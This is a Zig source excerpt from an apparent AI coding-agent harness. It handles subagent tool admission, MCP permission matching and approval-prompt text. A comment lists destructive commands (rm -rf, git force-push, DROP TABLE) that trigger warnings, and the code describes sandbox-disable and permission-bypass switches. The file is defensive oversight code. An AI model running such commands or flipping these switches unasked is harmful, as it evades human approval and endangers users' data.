    fn allowsErased(ctx: *const anyopaque, tool_name: []const u8) bool {
        const self: *const ToolVisibility = @ptrCast(@alignCast(ctx));
        return self.allows(tool_name);
    }
};

/// Drop every name `visibility` does not allow, in order. Caller frees the
/// result with `tool_registry.freeToolNames`; `names` is left untouched.
///
/// This is `filterByCliToolFlags`/`filterByToolRemoval` for the half of a
/// tool round that is names only -- the deferred MCP set. See `ToolVisibility`.
pub fn filterToolNames(
    allocator: std.mem.Allocator,
    names: []const []const u8,
    visibility: ToolVisibility,
) ![][]const u8 {
    var out = std.array_list.Managed([]const u8).init(allocator);
    errdefer {
        for (out.items) |n| allocator.free(n);
        out.deinit();
    }
    for (names) |name| {
        if (!visibility.allows(name)) continue;
        try out.ensureUnusedCapacity(1);
        out.appendAssumeCapacity(try allocator.dupe(u8, name));
    }
    return out.toOwnedSlice();
}

/// bench-r15: the admission half of an agent spec's `tools:` list, as opposed
/// to `ToolVisibility`/`filterAgentSchemas`, which are the FILTER half.
///
/// "Every entry in the subagent's `tools` list failed to match a usable tool,
/// so Claude Code refused to launch the subagent: with no tools, it couldn't
/// act" (errors, "Agent would be spawned with zero tools"). Without this a
/// typo -- the documented example is `Grpe` for `Grep` -- matched nothing,
/// the filter removed every schema, and the subagent was launched with an
/// empty tool set and came back with "an empty or confusing result", which is
/// precisely what the refusal exists to stop.
///
/// The gate is "DECLARED a non-empty list AND nothing in it resolved", never
/// "ended up with no tools", because the documented boundary is explicit in
/// both directions: "Omitting the `tools` field never triggers this refusal.
/// If you leave the `tools` list empty, or `disallowedTools` removes every
/// entry in it, Claude Code also skips the refusal and launches the subagent
/// without tools." So this reads `agent.tools` and nothing else -- not
/// `disallowed_tools`, not `--disallowedTools`, not a `permissions.deny`
/// entry, not `--restricted`. Every one of those can empty the effective set
/// of a list that resolved perfectly well, and none of them may turn into a
/// refusal to launch.
///
/// It is deliberately the CONSERVATIVE side of `agents.allowsTool`: an entry
/// is matched here as a name glob (`permission_rules.globMatch`), so
/// `mcp__github__*` with that server connected counts as resolved, while
/// `allowsTool` still compares entries by exact name. The two can therefore
/// disagree in one direction only -- a glob entry that resolves here but
/// filters nothing through -- which lands on "launch with no tools", the
/// pre-existing behaviour and the same arm the documented empty-list boundary
/// chooses. The reverse, refusing something `allowsTool` would have passed,
/// is the direction that must not happen, and cannot.
pub const AgentToolsAdmission = struct {
    /// Entries that named no tool at all: the documented "Unrecognized"
    /// group ("the entry matches no tool name, usually a typo such as `Grpe`
    /// for `Grep`"). Borrowed from the spec.
    unrecognized: []const []const u8,
    /// Pattern entries that are well formed but matched nothing in this
    /// session: the documented "Matched no tools in this session" group
    /// (`mcp__github__*` with no GitHub MCP server connected). A server this
    /// session has CONFIGURED but not listed yet does not land here -- see
    /// `agentMcpEntryAwaitsConfiguredServer`, which is where zcode's lazy
    /// connection is reconciled with the documented group. Borrowed from the
    /// spec.
    unmatched: []const []const u8,

    /// Must this spawn be refused? True only when the spec declared a
    /// non-empty `tools:` list and not one entry in it resolved.
    pub fn refuses(self: AgentToolsAdmission) bool {
        return self.unrecognized.len + self.unmatched.len > 0;
    }
};

/// Does one `tools:` entry have to be checked against the session's dynamic
/// tool set, rather than against the static builtin list alone? Only an MCP
/// name or a wildcard can, which is what keeps the common case (a list of
/// plain builtin names) from paying for a tool collection per spawn.
fn agentToolEntryNeedsSessionLookup(entry: []const u8) bool {
    if (std.mem.indexOfAny(u8, entry, "*?") != null) return true;
    return agentToolEntryIsMcp(entry);
}

fn agentToolEntryIsMcp(entry: []const u8) bool {
    return entry.len >= 5 and std.ascii.eqlIgnoreCase(entry[0..5], "mcp__");
}

/// Is this `mcp__…` entry about `server`?
///
/// `mcp__<server>` on its own names the whole server -- that is how an MCP
/// permission rule spells "every tool on this server", and the error's own
/// advice contrasts it with the longer form: "With the shorter
/// `mcp__reports`, which names a server called `reports`, the subagent gets
/// none of the `reports__v2` tools". Anything under `mcp__<server>__` is one
/// of that server's tools, or a glob over them.
///
/// A server name may itself contain `__` -- the documented example is
/// `reports__v2` in `mcp__reports__v2__get_totals` -- so the server is
/// matched whole rather than read off as the segment before the first `__`.
fn agentMcpEntryTargetsServer(entry: []const u8, server: []const u8) bool {
    if (!agentToolEntryIsMcp(entry)) return false;
    const rest = entry[5..];
    // `mcp__<server>`, including a glob that covers it (`mcp__*`, `mcp__git*`).
    if (permission_rules_mod.globMatchCase(rest, server, true)) return true;
    // `mcp__<server>__<anything>`.
    if (rest.len <= server.len + 2) return false;
    if (!std.ascii.eqlIgnoreCase(rest[0..server.len], server)) return false;
    return std.mem.eql(u8, rest[server.len .. server.len + 2], "__");
}

/// bench-r15 fix-up: is this entry about an MCP server this session has
/// CONFIGURED but whose tool names it does not know yet?
///
/// zcode connects MCP servers lazily. A server in `.mcp.json` or
/// `~/.claude.json` has no session and no cached `tools/list` until something
/// calls one of its tools: `mcp/client.loadsToolsUpfront` connects only an
/// `alwaysLoad` server and one this invocation passed with `--mcp-config`,
/// and even that startup phase "leaves the remaining servers for on-demand
/// connection" once its budget runs out. `tool_schemas` then drops such a
/// server from the collected set entirely (`cachedToolList(…) orelse
/// continue`), so on a cold session it contributes NO `mcp__<server>__…`
/// names -- and an agent whose `tools:` list names only its tools would be
/// refused outright, for being early rather than for being wrong.
///
/// The reference has no such state: it connects every configured server at
/// session start, so the documented "Matched no tools in this session ...
/// such as `mcp__github__*` with no GitHub MCP server connected" is about a
/// server that is not there, not one that is merely idle. Hence the line
/// drawn here: a configured server whose tools are still unknown RESOLVES,
/// and only an entry naming a server this session has never heard of is
/// reported as matching nothing. That is also the side of the ambiguity this
/// gate promises to land on (see `AgentToolsAdmission`) -- it may never
/// refuse something that would have worked.
///
/// A server whose tools this session DOES know (a live session, or a cached
/// `tools/list`) is skipped: its real names are already in the collected set,
/// so a miss against them is a real miss and reports as documented.
fn agentMcpEntryAwaitsConfiguredServer(entry: []const u8, mcp: ?*mcp_client.Client) bool {
    const client = mcp orelse return false;
    if (!agentToolEntryIsMcp(entry)) return false;
    const servers = client.list() catch return false;
    defer mcp_client.freeServers(client.allocator, servers);
    for (servers) |server| {
        if (client.isConnected(server.name)) continue;
        if (client.cachedToolList(server.name) != null) continue;
        if (agentMcpEntryTargetsServer(entry, server.name)) return true;
    }
    return false;
}

/// The tool NAME one `tools:`/`disallowedTools:` entry is about, with any
/// call-shape specifier dropped.
///
/// `disallowedTools` is documented as "Same format as `tools`", and an entry
/// there with a specifier "such as `Bash(git push *)`, still removes the
/// whole tool" -- so a specifier in either list names its tool, and
/// `tools: Bash(git log:*)` must resolve to `Bash` rather than be reported as
/// a misspelling of nothing.
///
/// One definition, shared with the rule that MATCHES those entries
/// (`agents.allowsTool`): this gate deciding an entry resolves while the
/// matcher read the raw text is how `tools: Bash(git log *)` passed admission
/// and then advertised no tools at all.
fn agentToolEntryName(entry: []const u8) []const u8 {
    return agents_mod.toolEntryHead(entry);
}

/// Does one entry resolve against any of `names`?
///
/// A name glob, plus the one MCP shorthand the error's own advice relies on:
/// `mcp__<server>` with no wildcard "names a server called `reports`", whose
/// tools are spelled `mcp__reports__…`, so a bare server entry resolves
/// against that server's tools even though it globs none of them. Widening
/// here can only ever ADMIT, which is the only direction this gate is allowed
/// to be wrong in.
fn agentToolEntryMatchesAny(entry: []const u8, names: []const []const u8) bool {
    for (names) |candidate| {
        if (permission_rules_mod.globMatchCase(entry, candidate, true)) return true;
        if (agentToolEntryIsMcp(entry) and
            candidate.len > entry.len + 2 and
            std.ascii.eqlIgnoreCase(candidate[0..entry.len], entry) and
            std.mem.eql(u8, candidate[entry.len .. entry.len + 2], "__")) return true;
    }
    return false;
}

/// Classify an agent spec's `tools:` list against the tools this session can
/// actually serve. See `AgentToolsAdmission` for what the verdict means and
/// what it deliberately ignores.
///
/// `mcp`/`browser` are the session's dynamic tool sources, consulted only
/// when an entry needs them (see `agentToolEntryNeedsSessionLookup`), and a
/// null pair simply means this session has none. The returned slices borrow
/// from `agent`, so they live exactly as long as it does; the scratch list
/// each one is built in belongs to `arena`.
pub fn admitAgentTools(
    arena: std.mem.Allocator,
    agent: *const agents_mod.AgentSpec,
    mcp: ?*mcp_client.Client,
    browser: ?*browser_bridge_mod.BrowserBridge,
) !AgentToolsAdmission {
    const none: AgentToolsAdmission = .{ .unrecognized = &.{}, .unmatched = &.{} };
    // The field was omitted, or the list is empty: never a refusal.
    if (agent.tools.len == 0) return none;
    // `*`/`all` is "every tool", which resolves by definition.
    if (agents_mod.allowsAllTools(agent)) return none;

    // The STATIC builtin list, not this round's advertised set: a tool whose
    // schema is deferred behind `ToolSearch`, or one the session shape leaves
    // out of the default set (`Glob`/`Grep`), is still a real tool name that
    // dispatch accepts, so measuring an entry against the advertised set
    // would refuse `tools: Grep` outright.
    const builtins = tool_registry.builtinSchemas();

    var unresolved = std.array_list.Managed([]const u8).init(arena);
    var needs_session = false;
    for (agent.tools) |raw_entry| {
        const entry = agentToolEntryName(raw_entry);
        if (entry.len == 0) continue;
        var resolved = false;
        for (builtins) |schema| {
            if (permission_rules_mod.globMatchCase(entry, schema.name, true)) {
                resolved = true;
                break;
            }
        }
        if (resolved) return none;
        if (agentToolEntryNeedsSessionLookup(entry)) needs_session = true;
        try unresolved.append(entry);
    }
    // Every entry was blank -- an empty list by another spelling, so the
    // documented empty-list boundary applies rather than the refusal.
    if (unresolved.items.len == 0) return none;

    var session_names: []const []const u8 = &.{};
    if (needs_session) {
        const schemas = tool_registry.collectSchemasWithOptions(arena, mcp, browser, .{
            // Every MCP tool advertised, so a name is never missed just
            // because this session would have deferred its schema.
            .mode = .upfront,
        }) catch &[_]types.ToolSchema{};
        const names = try arena.alloc([]const u8, schemas.len);
        for (schemas, 0..) |schema, idx| names[idx] = schema.name;
        session_names = names;
    }

    var unrecognized = std.array_list.Managed([]const u8).init(arena);
    var unmatched = std.array_list.Managed([]const u8).init(arena);
    for (unresolved.items) |entry| {
        if (agentToolEntryNeedsSessionLookup(entry)) {
            if (agentToolEntryMatchesAny(entry, session_names)) return none;
            // ...and a configured server this session has not listed yet
            // counts as resolved: see `agentMcpEntryAwaitsConfiguredServer`.
            if (agentMcpEntryAwaitsConfiguredServer(entry, mcp)) return none;
            try unmatched.append(entry);
        } else {
            try unrecognized.append(entry);
        }
    }
    return .{
        .unrecognized = unrecognized.items,
        .unmatched = unmatched.items,
    };
}

/// The documented refusal text for `admitAgentTools`, or null when the spec
/// is admissible. Caller owns the result.
///
/// The message groups the entries by what went wrong, as documented. zcode
/// has no "not available to subagents" tool set -- a subagent reaches the
/// same builtin registry the conversation does -- so that third documented
/// group has nothing to report here and is left out rather than guessed at.
pub fn zeroToolsRefusal(
    allocator: std.mem.Allocator,
    agent: *const agents_mod.AgentSpec,
    mcp: ?*mcp_client.Client,
    browser: ?*browser_bridge_mod.BrowserBridge,
) !?[]u8 {
    var scratch = std.heap.ArenaAllocator.init(allocator);
    defer scratch.deinit();
    const admission = try admitAgentTools(scratch.allocator(), agent, mcp, browser);
    if (!admission.refuses()) return null;

    var out = std_io.StringBuilder.init(allocator);
    errdefer out.deinit();
    const w = out.writer();
    try w.print(
        "Agent '{s}' would be spawned with zero tools \u{2014} refusing. Its tools list resolved to nothing: ",
        .{agent.name},
    );
    var groups: usize = 0;
    if (admission.unrecognized.len > 0) {
        try w.writeAll("unrecognized [");
        for (admission.unrecognized, 0..) |entry, idx| {
            if (idx > 0) try w.writeAll(", ");
            try w.writeAll(entry);
        }
        try w.writeAll("]");
        groups += 1;
    }
    if (admission.unmatched.len > 0) {
        if (groups > 0) try w.writeAll("; ");
        try w.writeAll("matched no tools in this session [");
        for (admission.unmatched, 0..) |entry, idx| {
            if (idx > 0) try w.writeAll(", ");
            try w.writeAll(entry);
        }
        try w.writeAll("]");
    }
    try w.writeAll(
        ". Fix the agent's tools frontmatter or pass a different subagent_type.",
    );
    return try out.toOwnedSlice();
}

/// mcp-ide-02: the deny-shaped half of `isToolBlockedByCliFlags` --
/// `--disallowedTools` only. A second name for the same call (the canonical
/// `mcp__server__tool` behind an `mcp_invoke` wrapper) must be able to be
/// DENIED by a flag without also having to appear in every allow-list.
pub fn isToolDeniedByCliFlags(cfg: *const @import("core/config.zig").Config, tool_name: []const u8) bool {
    return cfg.disallowed_tools.len > 0 and toolNameListContains(cfg.disallowed_tools, tool_name);
}

/// mcp-ide-02: the canonical `mcp__<server>__<tool>` name an `mcp_invoke` call
/// really targets, or null when this is not an `mcp_invoke` call (or its
/// arguments do not name both a server and a tool, in which case dispatch will
/// refuse it anyway). Caller owns the returned slice. Allocation failure
/// returns null: the generic `mcp_invoke` gate then applies, exactly as before.
pub fn mcpInvokeTargetName(allocator: std.mem.Allocator, name: []const u8, args: []const u8) ?[]u8 {
    if (!matchesToolName(name, &.{ "mcp_invoke", "McpInvoke", "mcp_call_tool" })) return null;
    const server = arg_parse.getArg(args, "server") orelse return null;
    const tool = arg_parse.getArg(args, "tool") orelse return null;
    if (server.len == 0 or tool.len == 0) return null;
    return mcp_name.buildMcpToolName(allocator, server, tool) catch null;
}

/// mcp-ide-02: decide a tool call against the rule store under BOTH names it
/// answers to -- the tool as called and, for `mcp_invoke`, the MCP tool it
/// actually reaches -- and keep the more restrictive verdict (deny > ask >
/// allow). Matching under both names is what makes
/// `deny: ["mcp__github__delete_repo"]` bite while leaving an existing
/// `allow: ["mcp_invoke"]` working.
fn decideWithMcpTarget(
    rules: *const permission_rules_mod.Store,
    mcp: ?*mcp_client.Client,
    cwd: []const u8,
    effective_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
) ?permission_rules_mod.DecideResult {
    const target = mcp_target orelse effective_name;
    // Which configured server really provides `target`. The allow grammar's
    // server-level form is a question about the registry, and the canonical
    // name cannot answer it -- see `permission_rules.CallContext.mcp_server`.
    // Null when there is no client, the name is not an MCP name, or nothing
    // claims it; the gate then reads the name the way it always has.
    const call: permission_rules_mod.CallContext = .{
        .mcp_server = if (mcp) |client| client.canonicalServerSegment(target) else null,
    };
    var winner = rules.decideCall(cwd, effective_name, args, call);
    if (mcp_target == null) return winner;
    if (rules.decideCall(cwd, target, args, call)) |decided| {
        const current = if (winner) |w| actionRestrictiveness(w.action) else -1;
        if (actionRestrictiveness(decided.action) > current) winner = decided;
    }
    return winner;
}

/// mcp-ide-02: the more restrictive of two risk classifications, used when one
/// call answers to two tool names (`mcp_invoke` and the `mcp__server__tool` it
/// reaches). `null` means "no second name", not "low risk".
fn mostRestrictiveRisk(a: types.RiskTier, b: ?types.RiskTier) types.RiskTier {
    const other = b orelse return a;
    return if (riskRestrictiveness(other) > riskRestrictiveness(a)) other else a;
}

fn riskRestrictiveness(tier: types.RiskTier) u8 {
    return switch (tier) {
        .LOW => 0,
        .MEDIUM => 1,
        .HIGH => 2,
        .BLOCKED => 3,
    };
}

fn actionRestrictiveness(action: permission_rules_mod.Action) i8 {
    return switch (action) {
        .allow => 0,
        .ask => 1,
        .deny => 2,
    };
}

pub fn filterByCliToolFlags(
    allocator: std.mem.Allocator,
    schemas: []const types.ToolSchema,
    cfg: *const @import("core/config.zig").Config,
) ![]types.ToolSchema {
    var out = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (out.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        out.deinit();
    }

    for (schemas) |schema| {
        if (isToolBlockedByCliFlags(cfg, schema.name)) continue;

        try out.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        out.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
        });
    }

    return out.toOwnedSlice();
}

/// The removal pass that runs alongside `filterByCliToolFlags`: drop every
/// schema one of the documented REMOVE switches takes out (see
/// `ToolRemoval`). Separate from the flag pass because its inputs are
/// different -- the settings rule store and the process environment, not just
/// `cfg`'s flag carriers -- and because it must run even when no tool flag
/// was passed at all.
///
/// Guard the call with `removal.any()` to skip the allocation when nothing
/// applies.
pub fn filterByToolRemoval(
    allocator: std.mem.Allocator,
    schemas: []const types.ToolSchema,
    removal: ToolRemoval,
) ![]types.ToolSchema {
    var out = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (out.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
            if (schema.search_hint.len > 0) allocator.free(schema.search_hint);
            if (schema.output_schema.len > 0) allocator.free(schema.output_schema);
        }
        out.deinit();
    }

    for (schemas) |schema| {
        if (removal.removes(schema.name)) continue;

        try out.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        errdefer allocator.free(dup_hint);
        const dup_search_hint = try allocator.dupe(u8, schema.search_hint);
        errdefer allocator.free(dup_search_hint);
        const dup_output_schema = try allocator.dupe(u8, schema.output_schema);
        out.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
            .search_hint = dup_search_hint,
            .output_schema = dup_output_schema,
            .max_result_size_chars = schema.max_result_size_chars,
        });
    }

    return out.toOwnedSlice();
}

// --- Approval helpers ---

pub fn approvalStateToString(state: types.ApprovalState) []const u8 {
    return @tagName(state);
}

/// What the audit record says about an approval state, beside the state
/// itself: who or what authorised the call.
pub fn approvalReasonOf(state: types.ApprovalState) []const u8 {
    return switch (state) {
        .auto_approved => "allowed by the permission mode or risk tier without asking",
        .user_approved => "a person approved it at the permission prompt",
        .session_approved => "covered by an always-allow given earlier in this session",
        .rule_approved => "a permission allow rule matched (for a compound Bash command: every part matched an allow rule or is a built-in read-only command)",
        .hook_approved => "a PreToolUse or PermissionRequest hook allowed it",
        .flag_approved => "allowed by --auto-approve-high or an approved plan, without asking",
        .bypass_approved => "permission prompts were bypassed (--dangerously-skip-permissions or bypassPermissions mode)",
        .denied => "denied",
        .blocked => "blocked by policy or a hard gate",
    };
}

/// Append `text` as a new "\n{text}" line onto `out[0..pos.*]`, truncating
/// (rather than dropping) `text` if it does not fully fit. Shared by every
/// advisory/suggestion line `buildApprovalDescription` appends so a long
/// note degrades gracefully instead of vanishing outright.
fn appendApprovalLine(out: []u8, pos: *usize, text: []const u8) void {
    if (pos.* >= out.len or out.len - pos.* < 2) return; // need "\n" + >=1 byte
    out[pos.*] = '\n';
    const room = out.len - pos.* - 1;
    const take = @min(text.len, room);
    @memcpy(out[pos.* + 1 ..][0..take], text[0..take]);
    pos.* += 1 + take;
}

/// Copy as much of `text` as fits into `out` verbatim (no `bufPrint`
/// template, so nothing is lost to formatting overhead). Used by
/// `fullDetailForApproval` so a Bash command/URL/query longer than any
/// fixed prefix-formatted line still comes through in full up to the
/// buffer's real capacity, instead of collapsing to a generic fallback
/// string the instant it does not fit a `bufPrint` call exactly.
fn copyFullOrClip(out: []u8, text: []const u8) []const u8 {
    const take = @min(text.len, out.len);
    @memcpy(out[0..take], text[0..take]);
    return out[0..take];
}

/// repl-ux-03: like `summarizeToolCallForProgress`, but for the approval
/// DIALOG BODY specifically -- the text a human reads before approving a
/// potentially dangerous action must never be silently clipped to a
/// spinner-line length (the old 60/80-char `clipText` calls the progress
/// line legitimately wants). The progress/spinner line stays short
/// (`summarizeToolCallForProgress` is unchanged and still used there);
/// this is the "show the whole thing" counterpart, used only when
/// building the approval message. Tool names with no full-detail case
/// here fall back to the (unclipped-for-them-anyway) progress summary.
pub fn fullDetailForApproval(out: []u8, name: []const u8, args: []const u8) []const u8 {
    const command = tool_registry.getArg(args, "command");
    const url = tool_registry.getArg(args, "url");
    const query = tool_registry.getArg(args, "query") orelse tool_registry.getArg(args, "q");

    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        if (tool_registry.getArg(args, "description")) |d| {
            const trimmed = std.mem.trim(u8, d, " \t\r\n\"'");
            if (trimmed.len > 0) {
                if (command) |cmd| {
                    if (std.fmt.bufPrint(out, "{s} -- {s}", .{ trimmed, cmd }) catch null) |line| return line;
                    return copyFullOrClip(out, cmd);
                }
                return copyFullOrClip(out, trimmed);
            }
        }
        if (command) |cmd| return copyFullOrClip(out, cmd);
        return "shell command";
    }
    if (matchesToolName(name, &.{ "WebFetch", "web_fetch", "HttpRequest", "http_request" })) {
        if (url) |u| {
            if (std.fmt.bufPrint(out, "fetch {s}", .{u}) catch null) |line| return line;
            return copyFullOrClip(out, u);
        }
        return "http request";
    }
    if (matchesToolName(name, &.{ "WebSearch", "web_search" })) {
        if (query) |q| {
            if (std.fmt.bufPrint(out, "search {s}", .{q}) catch null) |line| return line;
            return copyFullOrClip(out, q);
        }
        return "web search";
    }
    if (matchesToolName(name, &.{ "TaskRun", "task_run" })) {
        if (command) |cmd| {
            if (std.fmt.bufPrint(out, "run {s}", .{cmd}) catch null) |line| return line;
            return copyFullOrClip(out, cmd);
        }
    }
    return summarizeToolCallForProgress(out, name, args);
}

fn buildApprovalDescription(allocator: std.mem.Allocator, out: []u8, name: []const u8, args: []const u8, risk: types.RiskTier) []const u8 {
    var summary_buf: [4096]u8 = undefined;
    const summary = fullDetailForApproval(&summary_buf, name, args);

    // Write "{name} [{risk}]: " (always short) then copy as much of the
    // full-detail summary as fits, rather than a single `bufPrint` over
    // the whole line -- a `bufPrint` that overflows fails atomically and
    // used to fall back to the bare tool name, discarding the command
    // entirely. This way a command longer than `out` still comes through
    // up to the buffer's real capacity instead of vanishing outright.
    const prefix = std.fmt.bufPrint(out, "{s} [{s}]: ", .{ name, types.riskTierToString(risk) }) catch return name;
    var pos: usize = prefix.len;
    const room = if (out.len > pos) out.len - pos else 0;
    const take = @min(summary.len, room);
    @memcpy(out[pos..][0..take], summary[0..take]);
    pos += take;

    // bash-shell-05: append an advisory note for reversible-but-risky bash
    // commands (git force-push, rm -rf, DROP TABLE, ...). Advisory only -- this
    // does not change risk tier or auto-approval.
    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        // The prompt has to say what is actually being approved. A call
        // carrying `dangerouslyDisableSandbox` runs outside sandbox-exec/bwrap
        // with full host access, and nothing else on screen shows it: the REPL
        // footer reports the SESSION profile, which a per-call override does
        // not change. Without this line the user answers "approve `npm
        // install`?" while the real question is "approve `npm install` with no
        // isolation?".
        if (arg_parse.sandboxDisableRequested(args)) {
            appendApprovalLine(out, &pos, "WARNING: runs with the sandbox DISABLED -- full host access, outside the workspace");
        }
        if (tool_registry.getArg(args, "command")) |command| {
            if (destructive_warning.warning(command)) |note| {
                appendApprovalLine(out, &pos, note);
            }

            // repl-ux-03: derive a concrete "Suggested allow-rules: Bash(<rule>)"
            // line for a single (non-compound) Bash command -- so the
            // overlay's "don't ask again" option can name an actual
            // command/prefix instead of only the generic "for Bash this
            // session" (mirrors the reference's Haiku-suggested prefix row /
            // generateShellSuggestionsLabel).
            //
            // `permission_grant_store.bashRuleContent`, not `command_prefix.
            // extract` directly, because that store is what a "don't ask
            // again" answer actually WRITES. Deriving the row from a second,
            // broader heuristic made the dialog name a rule the store did not
            // save (and, for a command with no known subcommand, a rule far
            // broader than the one it saved): the row must name the rule the
            // keypress persists, or it is not consent to it.
            //
            // A compound command saves one rule per segment (see
            // `permission_grant_store.bashRuleContents`), so the line lists
            // each of them.
            if (permission_grant_store.bashRuleContents(allocator, command) catch null) |rule_contents| {
                defer permission_grant_store.freeRules(allocator, rule_contents);
                var rule_buf: [1280]u8 = undefined;
                var rw = std.Io.Writer.fixed(&rule_buf);
                const complete = blk: {
                    rw.writeAll("Suggested allow-rules:") catch break :blk false;
                    for (rule_contents) |rule_content| rw.print(" {s}({s})", .{ name, rule_content }) catch break :blk false;
                    break :blk true;
                };
                // A line cut short would name rules other than the ones saved.
                if (complete) appendApprovalLine(out, &pos, rw.buffered());
            }
        }
    }

    // Phase 9 Task 3 (tools-03): for a WebFetch against a non-preapproved host,
    // append a suggested `domain:<host>` allow-rule so the user can grant the
    // host once and skip future prompts (mirrors the reference's
    // webFetchToolInputToPermissionRuleContent suggestion). Preapproved hosts
    // never reach the ask path (policy downgrades them to LOW), so we skip
    // the note for them too.
    if (matchesToolName(name, &.{ "WebFetch", "web_fetch" })) {
        if (tool_registry.getArg(args, "url")) |url| {
            var note_buf: [128]u8 = undefined;
            if (webFetchSuggestionNote(&note_buf, url)) |note| {
                appendApprovalLine(out, &pos, note);
            }
        }
    }
    return out[0..pos];
}

/// Build the "approve once, or add allow rule `domain:<host>`" advisory note for
/// a WebFetch approval prompt. Returns null when the URL has no parseable host
/// or when the host is already preapproved (those never reach the ask path).
/// Writes into `buf` and returns the slice; pure, no allocation, unit-testable.
fn webFetchSuggestionNote(buf: []u8, url: []const u8) ?[]const u8 {
    const trimmed = std.mem.trim(u8, url, " \t\"'");
    if (trimmed.len == 0) return null;
    const web_preapproved = @import("core/web_preapproved.zig");
    if (web_preapproved.isPreapprovedUrl(trimmed)) return null;
    const ssrf_guard = @import("core/ssrf_guard.zig");
    const host = ssrf_guard.extractHost(trimmed) orelse return null;
    if (host.len == 0) return null;
    return std.fmt.bufPrint(
        buf,
        "Approve once, or add allow rule domain:{s} to skip future prompts for this host.",
        .{host},
    ) catch null;
}

pub fn stdinApprovalPrompt(message: []const u8) !types.ApprovalResponse {
    const stdout = std_io.stdoutWriter();
    try stdout.print("{s} [y/a/N] ", .{message});

    const stdin = std_io.stdinReader();
    var buf: [64]u8 = undefined;
    var len: usize = 0;

    while (true) {
        const b = stdin.readByte() catch |err| switch (err) {
            error.EndOfStream => break,
            else => return err,
        };

        if (b == '\n' or b == '\r') break;
        if (b == 127 or b == 8) {
            if (len > 0) len -= 1;
            continue;
        }
        if (len < buf.len) {
            buf[len] = b;
            len += 1;
        }
    }

    try stdout.writeByte('\n');
    const trimmed = std.mem.trim(u8, buf[0..len], " \t\r\n");
    if (trimmed.len == 0) return .deny;
    if (trimmed[0] == 'y' or trimmed[0] == 'Y') return .approve;
    if (trimmed[0] == 'a' or trimmed[0] == 'A') return .approve_always;
    return .deny;
}

pub fn stdinApprovalPromptWithCtx(ctx: *anyopaque, message: []const u8) !types.ApprovalResponse {
    _ = ctx;
    return stdinApprovalPrompt(message);
}

// --- Tool execution ---

pub const ToolExecContext = struct {
    allocator: std.mem.Allocator,
    cwd: []const u8,
    cfg: *const @import("core/config.zig").Config,
    policy: *@import("policy/policy.zig").Policy,
    mcp: *mcp_client.Client,
    browser: ?*browser_bridge_mod.BrowserBridge,
    audit: *@import("core/logger.zig").AuditLogger,
    active_agent: ?agents_mod.AgentSpec,
    interactive: bool,
    auto_approve_high: bool,
    plan_approved: bool,
    yolo_mode: bool,
    approval_handler: ?ApprovalHandler,
    ask_user_ctx: ?*anyopaque,
    ask_user_fn: ?agent_runtime.AskUserPromptFn,
    session_approved_tools: *std.StringHashMap(void),
    permission_rules: ?*permission_rules_mod.Store,
    cloud_telemetry_opt_in: bool,
    control_plane_url: []const u8,
    control_plane_token: []const u8,
    /// False when the workspace is not a git repository. Git tools are then
    /// refused at dispatch with a directive message, instead of being run and
    /// failing with a confusing "fatal: not a git repository" that weak models
    /// retry in a loop. Defaults true so non-main call sites are unaffected.
    is_git_repo: bool = true,
    /// Set by `sandboxDisableGate` when a human explicitly approved THIS
    /// call's `dangerouslyDisableSandbox` request. `resolveBashSandboxProfile`
    /// refuses to swap in `danger-full-access` without it, so the override is
    /// a gate rather than a risk tier: a hook `allow`, an `allow Bash` rule,
    /// acceptEdits auto-allow or a session grant all skip the tier-driven
    /// prompt, and before this flag existed each of them also skipped the only
    /// thing standing between a model-supplied flag and an unsandboxed shell.
    /// Never set by anything but that gate, and false by default, so any
    /// future path that bypasses the gate loses the override instead of
    /// silently taking it.
    sandbox_override_approved: bool = false,
    /// Set by `pathSafetyGate` when a human approved this call's sensitive
    /// path. Threaded into `ToolExecutionRequest.path_safety_approved` so the
    /// handler-level floor (which also guards direct, ungated callers) honours
    /// the answer instead of refusing the operation the user just approved.
    path_safety_approved: bool = false,
    /// Additional workspace roots registered via `/add-dir`. Paths inside any
    /// of these are treated as in-bounds by the sandbox, just like paths
    /// inside `cwd`. The slice is borrowed -- the runtime owns its lifetime
    /// for the session. Defaults empty so non-main call sites are unaffected.
    additional_directories: []const []const u8 = &.{},
    /// `permissions.blockWritesOutsideWorkingDirectories`, resolved once at
    /// session start (it is a settings read, not something to repeat per tool
    /// call). While it is on, a bare `Write`/`Edit`/`NotebookEdit` allow rule
    /// does NOT widen the in-bounds path set -- the key's whole purpose is to
    /// take that grant back. Defaults false so non-main call sites behave as
    /// they did.
    block_writes_outside_working_dirs: bool = false,
    /// `permissions.blockReadsOutsideWorkingDirectories`, the read-side twin
    /// of the key above and resolved the same way (once, at session start).
    /// While it is on, a bare `Read`/`Grep`/`Glob`/`NotebookRead` allow rule
    /// does NOT widen the in-bounds path set: "the file tools refuse reads
    /// there ... in every permission mode, including `bypassPermissions`".
    /// Defaults false so non-main call sites behave as they did.
    block_reads_outside_working_dirs: bool = false,
    /// Live Claude Code permission mode for this session, threaded from the REPL
    /// (Shift+Tab cycling, Task 3). When set, the gate prefers its reference
    /// spelling over `cfg.approval_mode` so the reference modes
